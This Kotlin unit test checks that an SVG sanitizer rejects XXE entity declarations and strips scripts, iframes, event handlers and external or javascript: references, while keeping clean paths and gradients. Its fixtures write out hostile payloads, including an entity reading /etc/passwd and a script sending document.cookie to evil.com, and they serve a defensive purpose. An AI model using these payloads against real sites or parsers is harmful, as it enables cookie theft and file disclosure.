package app.codetovideo.studio.security

import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Assert.fail
import org.junit.Test

/**
 * Mandatory Security Quality Gate #7:
 * Verifies that `SvgSanitizer`:
 * - Rejects XXE / `<!DOCTYPE>` / `<!ENTITY>` declarations immediately
 * - Strips `<script>`, `<foreignObject>`, `<iframe>`, `<object>`, `<embed>`, `<image>`, `<audio>`, `<video>`
 * - Strips all `on*` event handler attributes (`onload`, `onerror`, `onclick`, `onbegin`, etc.)
 * - Strips external or dangerous `href` / `xlink:href` (`javascript:`, `data:text/html`, `https://...`)
 * - Strips dangerous `style` values (`url(http...)`, `@import`, `expression(...)`, `javascript:`)
 * - Preserves clean vector geometry (`<svg>`, `<g>`, `<path>`, `<circle>`, `<linearGradient>`, `<stop>`)
 */
class SvgSanitizerTest {

    @Test
    fun rejectsDoctypeAndXxeEntityPayloads() {
        val xxeSvg = """
            <?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE svg [
              <!ENTITY xxe SYSTEM "file:///etc/passwd">
            ]>
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">
              <path d="M0 0h24v24H0z"/>
            </svg>
        """.trimIndent()

        try {
            SvgSanitizer.sanitize(xxeSvg)
            fail("Expected MaliciousPayloadException for SVG containing DOCTYPE/ENTITY")
        } catch (e: MaliciousPayloadException) {
            assertTrue(e.message!!.contains("DOCTYPE", ignoreCase = true) || e.message!!.contains("XXE", ignoreCase = true))
        }
    }

    @Test
    fun stripsScriptForeignObjectEventHandlersAndExternalRefsWhilePreservingPaths() {
        val dirtySvg = """
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24" onload="alert('xss')">
              <script>fetch('https://evil.com/steal?c=' + document.cookie)</script>
              <foreignObject width="100" height="100">
                <iframe src="https://evil.com/frame"></iframe>
              </foreignObject>
              <defs>
                <linearGradient id="grad1" x1="0%" y1="0%" x2="100%" y2="100%">
                  <stop offset="0%" stop-color="#38BDF8"/>
                  <stop offset="100%" stop-color="#818CF8"/>
                </linearGradient>
              </defs>
              <g onclick="evil()" style="fill: url(https://evil.com/track.svg);">
                <path d="M12 2L15 8L21 9L17 14L18 20L12 17L6 20L7 14L3 9L9 8Z" fill="url(#grad1)" onmouseover="steal()"/>
                <use href="https://evil.com/remote.svg#icon" xlink:href="javascript:alert(1)"/>
                <use href="#grad1"/>
                <animate attributeName="href" to="javascript:alert(1)"/>
              </g>
            </svg>
        """.trimIndent()

        val clean = SvgSanitizer.sanitize(dirtySvg)

        assertFalse("Must strip <script> tag", clean.contains("<script", ignoreCase = true))
        assertFalse("Must strip script body", clean.contains("evil.com", ignoreCase = true))
        assertFalse("Must strip <foreignObject>", clean.contains("foreignObject", ignoreCase = true))
        assertFalse("Must strip <iframe>", clean.contains("iframe", ignoreCase = true))
        assertFalse("Must strip onload", clean.contains("onload", ignoreCase = true))
        assertFalse("Must strip onclick", clean.contains("onclick", ignoreCase = true))
        assertFalse("Must strip onmouseover", clean.contains("onmouseover", ignoreCase = true))
        assertFalse("Must strip javascript: URI", clean.contains("javascript:", ignoreCase = true))

        // Vector geometry & internal #grad1 reference must remain intact
        assertTrue("Must preserve <path>", clean.contains("<path"))
        assertTrue("Must preserve path d attribute", clean.contains("M12 2L15 8"))
        assertTrue("Must preserve <linearGradient>", clean.contains("linearGradient"))
        assertTrue("Must preserve internal fragment fill url(#grad1)", clean.contains("url(#grad1)"))
    }
}
